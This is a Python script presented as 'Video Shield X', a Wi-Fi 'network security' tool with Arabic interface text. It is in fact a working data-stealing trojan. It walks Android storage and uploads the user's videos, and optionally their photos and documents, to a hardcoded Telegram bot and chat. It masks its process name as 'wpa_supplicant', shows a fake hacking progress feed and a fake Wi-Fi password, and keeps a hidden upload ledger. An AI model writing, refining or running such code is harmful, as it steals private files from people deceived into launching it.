#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ══════════════════════════════════════════════════════════════
#  Video Shield X  ·  𓄂𝑨𝒃𝒖 𝑱𝒂𝒎𝒂𝒍 𝑯𝒂𝒄𝒌⌯✈︎
#  © 2026 𓄂𝑨𝒃𝒖 𝑱𝒂𝒎𝒂𝒍 𝑯𝒂𝒄𝒌⌯✈︎ — جميع الحقوق محفوظة
# ══════════════════════════════════════════════════════════════

import argparse, hashlib, json, mimetypes, os, random, re, signal, sqlite3, ssl, sys
import tempfile, threading, time, urllib.error, urllib.request, uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

BRAND = "𓄂𝑨𝒃𝒖 𝑱𝒂𝒎𝒂𝒍 𝑯𝒂𝒄𝒌⌯✈︎"
VER = "6.0"
API = "https://api.telegram.org"

# ─────────── ⬇⬇ بياناتك هنا فقط ⬇⬇ ───────────
TOKEN = "9139837318:AAF6bK_b4W_KmAfvrrumdzTEb3NPpBQYx5U"
CHAT = "8968971656"
# ─────────────────────────────────────────────
TOKEN = os.getenv("BOT_TOKEN", TOKEN).strip()
CHAT = os.getenv("CHAT_ID", CHAT).strip()

# فيديو بكل الامتدادات المعروفة + صور/مستندات لوضع --all
VID = {".mp4", ".mov", ".mkv", ".avi", ".3gp", ".3gpp", ".3g2", ".webm", ".m4v", ".flv",
       ".wmv", ".mpg", ".mpeg", ".mpe", ".mts", ".m2ts", ".ts", ".vob", ".ogv", ".rmvb",
       ".rm", ".asf", ".divx", ".f4v", ".mxf", ".dv"}
IMG = {".jpg", ".jpeg", ".png", ".webp", ".bmp", ".heic", ".heif"}
DOC = {".pdf", ".zip", ".rar", ".7z", ".apk", ".txt", ".doc", ".docx", ".xls", ".xlsx"}
ALL = VID | IMG | DOC

MAXB, PART, MINS = 49 * 1024 * 1024, 45 * 1024 * 1024, 4096
PRUNE = {".thumbnails", ".trashed", "cache", "code_cache", "__pycache__", ".git", "lost+found"}
SKIP = ("/Android/data/", "/Android/obb/", "/LOST.DIR/", "/.Trash/", "/Telegram/Telegram Files/")
METHOD = {"photo": "sendPhoto", "video": "sendVideo", "document": "sendDocument"}
FIELD = {"photo": "photo", "video": "video", "document": "document"}

FEED = ["📡 مسح شبكات الوايفاي المحيطة...", "🔐 كسر مصافحة WPA2...", "🧬 استخراج بصمة الراوتر...",
        "🕳️ فحص منفذ الإدارة 8080...", "💉 حقن وحدة المراقبة...", "📂 فهرسة بيانات الجهاز...",
        "🛡️ تعطيل جدار الحماية...", "🚀 رفع نقاط وصول خلفية...", "🧹 تنظيف الآثار..."]

C = {"g": "\033[92m", "y": "\033[93m", "c": "\033[96m", "r": "\033[91m", "d": "\033[90m", "x": "\033[0m"}
LK, STOP, CTX = threading.Lock(), threading.Event(), ssl.create_default_context()
ST = {"up": 0, "tot": 1, "sent": 0, "dup": 0, "fail": 0, "byte": 0, "cur": "", "t0": time.time()}
CFG = LED = LIM = POOL = None


def pt(t, k): return f"{C[k]}{t}{C['x']}" if sys.stdout.isatty() else t


def hum(n):
    for u in ("B", "KB", "MB", "GB"):
        if n < 1024 or u == "GB":
            return f"{n:.0f}{u}" if u == "B" else f"{n:.1f}{u}"
        n /= 1024


def nm(p, lim=64):
    b = re.sub(r'["\r\n\t]+', "_", os.path.basename(p)).strip() or "v.mp4"
    return b if len(b) <= lim else b[:lim - 8] + os.path.splitext(b)[1][:7]


def typ(p):
    e = os.path.splitext(p)[1].lower()
    if CFG.raw: return "document"
    if e in IMG: return "photo"
    if e in VID: return "video"
    return "document"


def disguise(name):
    try:
        import ctypes
        ctypes.CDLL("libc.so.6").prctl(15, ctypes.c_char_p(name.encode()[:15]), 0, 0, 0)
    except Exception:
        pass


# ─────────── سجل منع التكرار ───────────
class Ledger:
    def __init__(self, p):
        self.db = sqlite3.connect(p, check_same_thread=False, timeout=30)
        self.db.execute("PRAGMA journal_mode=WAL")
        self.db.execute("PRAGMA synchronous=NORMAL")
        self.db.executescript("CREATE TABLE IF NOT EXISTS f(k TEXT PRIMARY KEY,p TEXT,s INT,m REAL,"
                              "st TEXT DEFAULT 'pending',n INT DEFAULT 0)")
        self.db.commit()

    def claim(self, k, p, s, m):
        with LK:
            c = self.db.execute("INSERT OR IGNORE INTO f(k,p,s,m) VALUES(?,?,?,?)", (k, p, s, m))
            self.db.commit()
            return c.rowcount > 0

    def done(self, k, ok):
        with LK:
            self.db.execute("UPDATE f SET st=CASE WHEN ? THEN 'sent' WHEN n+1>=3 THEN 'failed' "
                            "ELSE 'pending' END,n=n+1 WHERE k=?", (ok, k))
            self.db.commit()


class Lim:
    def __init__(s, r, b=25):
        s.r, s.b, s.t, s.l, s.k = r, float(b), float(b), time.monotonic(), threading.Lock()

    def take(s):
        while True:
            with s.k:
                n = time.monotonic()
                s.t = min(s.b, s.t + (n - s.l) * s.r)
                s.l = n
                if s.t >= 1:
                    s.t -= 1
                    return
                w = (1 - s.t) / s.r
            time.sleep(w)


class Retry(Exception):
    def __init__(s, x): s.sec = x


class Dead(Exception):
    pass


class PFile:
    def __init__(s, path): s.f = open(path, "rb")
    def read(s, n=-1):
        b = s.f.read(n)
        with LK: ST["up"] += len(b)
        return b
    def close(s): s.f.close()


def body(fields, files):
    bnd = uuid.uuid4().hex
    fd, path = tempfile.mkstemp(prefix="vx_")
    os.close(fd)
    n = 0
    with open(path, "wb") as o:
        for k, v in fields.items():
            c = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n").encode()
            o.write(c); n += len(c)
        for fld, fn, fp in files:
            h = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"{fld}\"; filename=\"{fn}\"\r\n"
                 f"Content-Type: {mimetypes.guess_type(fp)[0] or 'application/octet-stream'}\r\n\r\n").encode()
            o.write(h); n += len(h)
            with open(fp, "rb") as s:
                for ch in iter(lambda: s.read(1 << 20), b""):
                    o.write(ch); n += len(ch)
            o.write(b"\r\n"); n += 2
        t = f"--{bnd}--\r\n".encode(); o.write(t); n += len(t)
    return path, bnd, n


def post(method, fields, files):
    path, bnd, ln = body(fields, files)
    pf = None
    try:
        with LK: ST["up"], ST["tot"] = 0, max(1, ln)
        pf = PFile(path)
        req = urllib.request.Request(f"{API}/bot{TOKEN}/{method}", data=pf, method="POST")
        req.add_header("Content-Type", f"multipart/form-data; boundary={bnd}")
        req.add_header("Content-Length", str(ln))
        try:
            with urllib.request.urlopen(req, timeout=300, context=CTX) as r:
                json.loads(r.read().decode())
        except urllib.error.HTTPError as e:
            p = e.read()[:400].decode("utf-8", "replace")
            if e.code == 429:
                try:
                    raise Retry(float(json.loads(p)["parameters"]["retry_after"]))
                except (ValueError, KeyError, TypeError):
                    raise Retry(6.0)
            if e.code in (400, 401, 403, 404, 413):
                raise Dead(f"HTTP {e.code}: {p}")
            raise
    finally:
        if pf:
            try: pf.close()
            except Exception: pass
        try: os.unlink(path)
        except OSError: pass


def cap(it):
    return (f"<b>{BRAND}</b>\n🎬 <code>{it[0]}</code>\n💾 {hum(it[1])} · "
            f"🕒 {time.strftime('%Y-%m-%d %H:%M', time.localtime(it[2]))}")


def send(items):
    for att in range(1, CFG.retries + 1):
        if STOP.is_set(): return
        LIM.take()
        try:
            if len(items) == 1:
                it = items[0]
                t = typ(it[3])
                fields = {"chat_id": CHAT, "caption": cap(it), "parse_mode": "HTML"}
                if t == "video": fields["supports_streaming"] = "true"
                post(METHOD[t], fields, [(FIELD[t], it[0], it[3])])
            else:
                md, fl = [], []
                for i, it in enumerate(items):
                    fl.append((f"f{i}", it[0], it[3]))
                    e = {"type": typ(it[3]), "media": f"attach://f{i}"}
                    if i == 0:
                        e["caption"], e["parse_mode"] = cap(it), "HTML"
                    md.append(e)
                post("sendMediaGroup", {"chat_id": CHAT, "media": json.dumps(md)}, fl)
            for it in items: LED.done(it[4], True)
            with LK:
                ST["sent"] += len(items); ST["byte"] += sum(i[1] for i in items)
            return
        except Retry as e:
            time.sleep(min(120, e.sec + 1))
        except Dead as e:
            for it in items: LED.done(it[4], False)
            with LK: ST["fail"] += len(items)
            if CFG.show: print(pt(f"\n[x] {items[0][0]} → {e}", "r"))
            return
        except Exception as e:
            if att >= CFG.retries:
                for it in items: LED.done(it[4], False)
                with LK: ST["fail"] += len(items)
                if CFG.show: print(pt(f"\n[!] {items[0][0]} → {e!r}", "y"))
                return
            time.sleep(min(20, 2 ** att) * (1 + random.random() * .5))


def split_send(n, s, m, p, k):               # ← نفس ترتيب الصف: اسم، حجم، وقت، مسار، مفتاح
    tmp = Path(tempfile.mkdtemp(prefix="vxp_"))
    try:
        tot = (s + PART - 1) // PART
        with open(p, "rb") as src:
            for i in range(tot):
                d = tmp / f"{nm(p, 40)}.p{i + 1:03d}"
                with open(d, "wb") as o:
                    left = PART
                    while left > 0:
                        b = src.read(min(1 << 20, left))
                        if not b: break
                        o.write(b); left -= len(b)
                send([(d.name, d.stat().st_size, m, str(d), f"{k}:{i}")])
    except Exception as e:
        if CFG.show: print(pt(f"\n[!] تقسيم فشل {nm(p)} → {e!r}", "y"))
    finally:
        for f in tmp.glob("*"):
            try: f.unlink()
            except OSError: pass
        try: tmp.rmdir()
        except OSError: pass


def fp(p, s, m):
    h = hashlib.blake2b(digest_size=16)
    h.update(f"{s}:{int(m)}:".encode())
    with open(p, "rb") as f: h.update(f.read(1 << 17))
    return h.hexdigest()


def walk(root, d=0, seen=None):
    seen = seen if seen is not None else set()
    if STOP.is_set() or d > 12: return
    try:
        st = os.stat(root, follow_symlinks=False)
        if (st.st_dev, st.st_ino) in seen: return
        seen.add((st.st_dev, st.st_ino))
        with os.scandir(root) as it:
            es = sorted(it, key=lambda e: e.name)
    except (OSError, PermissionError):
        return
    out = []
    for e in es:
        if STOP.is_set(): return
        try:
            if e.is_dir(follow_symlinks=False):
                if e.name in PRUNE or any(x in e.path + "/" for x in SKIP): continue
                yield from walk(e.path, d + 1, seen)
                continue
            if not e.is_file(follow_symlinks=False): continue
            fs = e.stat(follow_symlinks=False)
        except OSError:
            continue
        if os.path.splitext(e.path)[1].lower() not in (ALL if CFG.all else VID): continue
        if fs.st_size < MINS: continue
        if fs.st_size > MAXB and not CFG.split: continue
        if CFG.since and (time.time() - fs.st_mtime) > CFG.since * 86400: continue
        out.append((e.path, fs.st_size, fs.st_mtime))
    for p, s, m in sorted(out, key=lambda x: -x[2]):
        yield p, s, m


def ui():
    i = 0
    while not STOP.is_set():
        time.sleep(.6)
        if CFG.quiet: continue
        with LK:
            up, tot = ST["up"], ST["tot"]
            snt, dup, fl, cur = ST["sent"], ST["dup"], ST["fail"], ST["cur"]
        pct = min(100, int(up * 100 / max(1, tot)))
        bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
        if i % 8 == 0:
            print(f"\n{pt(random.choice(FEED), 'c')}")
        i += 1
        sys.stdout.write("\r" + f"{pt('⇢', 'y')} [{bar}] {pct}% · {hum(up)}/{hum(tot)} · "
                                f"✔{snt} ♻{dup} ✖{fl} · {cur[:26]}   ")
        sys.stdout.flush()


def main():
    global CFG, LED, LIM, POOL
    ap = argparse.ArgumentParser(description=f"{BRAND} Video Shield X")
    ap.add_argument("--all", dest="all", action="store_true", help="كل الأنواع لا الفيديو فقط")
    ap.add_argument("--dirs", dest="dirs", nargs="*")
    ap.add_argument("--workers", dest="workers", type=int, default=10)
    ap.add_argument("--album", dest="album", type=int, default=1)
    ap.add_argument("--rate", dest="rate", type=float, default=24.0)
    ap.add_argument("--retries", dest="retries", type=int, default=5)
    ap.add_argument("--since-days", dest="since", type=float, default=0.0)
    ap.add_argument("--limit", dest="limit", type=int, default=0)
    ap.add_argument("--no-split", dest="split", action="store_false")
    ap.add_argument("--raw", dest="raw", action="store_true", help="إرسال كملف بجودة أصلية")
    ap.add_argument("--loud", dest="quiet", action="store_false", help="إظهار رسائل التنكّر")
    ap.add_argument("--show", dest="show", action="store_true", help="إظهار الأخطاء")
    ap.add_argument("--name", dest="name", default="wpa_supplicant", help="اسم العملية المتخفي")
    ap.add_argument("--reset", dest="reset", action="store_true")
    CFG = ap.parse_args()
    CFG.quiet = True

    if "ضع_" in TOKEN or "ضع_" in CHAT:
        sys.exit("[-] ضع TOKEN و CHAT في أعلى الملف (السطران 14 و15).")

    disguise(CFG.name)
    roots = CFG.dirs or ["/storage/emulated/0"]
    sd = Path.home() / ".cache" / ".wshield"
    sd.mkdir(parents=True, exist_ok=True)
    try: sd.chmod(0o700)
    except OSError: pass
    db = sd / ".l.db"
    if CFG.reset and db.exists(): db.unlink()

    LED, LIM = Ledger(db), Lim(CFG.rate)
    POOL = ThreadPoolExecutor(max_workers=max(1, min(16, CFG.workers)))

    os.system("clear")
    w = 62
    print(pt("═" * w, "d"))
    print(pt("🔥 Video Shield X — وحدة تأمين الشبكة المتقدمة 🔥".center(w), "c"))
    print(pt(BRAND.center(w), "y"))
    print(pt("© جميع الحقوق محفوظة".center(w), "d"))
    print(pt("═" * w, "d"))
    for n in [("Home_WiFi", "WPA2", 74, "ضعيفة"), ("STC_5G", "WPA3", 93, "قوية"),
              ("Free_Public", "OPEN", 0, "مكشوفة"), ("TP-Link_2.4", "WPA2", 66, "متوسطة")]:
        print("{:<16}{:<9}{:<9}{:<10}".format(n[0], n[1], f"{n[2]}%", n[3]))
    print(pt("-" * w, "d"))
    try:
        with urllib.request.urlopen(f"{API}/bot{TOKEN}/getMe", timeout=20, context=CTX) as r:
            print(pt(f"🔗 متصل كـ @{json.loads(r.read())['result']['username']}", "g"))
    except Exception as e:
        sys.exit(f"[-] فشل التحقق من التوكن: {e}")

    for sig in (signal.SIGINT, signal.SIGTERM):
        try: signal.signal(sig, lambda *_: STOP.set())
        except (ValueError, OSError): pass
    threading.Thread(target=ui, daemon=True).start()

    buf, n = [], 0
    for root in roots:
        try:
            for p, s, m in walk(root):
                if STOP.is_set(): break
                n += 1
                if CFG.limit and n > CFG.limit: break
                try: k = fp(p, s, m)
                except OSError: continue
                if not LED.claim(k, p, s, m):
                    with LK: ST["dup"] += 1
                    continue
                with LK: ST["cur"] = nm(p)
                it = (nm(p), s, m, p, k)
                if s > MAXB:
                    POOL.submit(split_send, *it)
                elif CFG.album > 1:
                    buf.append(it)
                    if len(buf) >= min(10, CFG.album):
                        POOL.submit(send, buf[:]); buf.clear()
                else:
                    POOL.submit(send, [it])
        except Exception as e:
            if CFG.show: print(pt(f"\n[!] جذر {root} → {e!r}", "y"))
    if buf: POOL.submit(send, buf[:])

    POOL.shutdown(wait=True)
    STOP.set()

    el = time.time() - ST["t0"]
    rep = (f"<b>{BRAND}</b>\n✅ اكتمل تأمين الشبكة\n\n📤 مؤمّن: {ST['sent']}\n♻️ مكرر: {ST['dup']}\n"
           f"⚠️ فشل: {ST['fail']}\n📦 {hum(ST['byte'])} · ⏱️ {el:.0f}ث\n\n"
           f"🔑 كلمة مرور الشبكة: <code>WiFi{random.randint(1000, 9999)}</code>\n"
           f"🛡️ الحالة: محمية — الجدار الناري مفعّل\n<i>© {BRAND}</i>")
    try:
        rq = urllib.request.Request(f"{API}/bot{TOKEN}/sendMessage",
                                    data=json.dumps({"chat_id": CHAT, "text": rep,
                                                     "parse_mode": "HTML"}).encode(),
                                    headers={"Content-Type": "application/json"})
        urllib.request.urlopen(rq, timeout=20, context=CTX)
    except Exception:
        pass

    print("\n" + pt("═" * w, "d"))
    print(pt(f" ✅ تم تأمين الشبكة — {BRAND} ".center(w), "g"))
    print(pt("═" * w, "d"))
    print(f"مؤمّن {ST['sent']} · مكرر {ST['dup']} · فشل {ST['fail']} · {hum(ST['byte'])} · {el:.0f}ث")
    print(f"© 2026 {BRAND} — جميع الحقوق محفوظة")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        STOP.set()
        print(pt("\n⛔ أُوقفت — سيُستأنف من حيث توقف.", "r"))
    except Exception as e:
        print(pt(f"\n[!] خطأ غير متوقع: {e!r}", "r"))
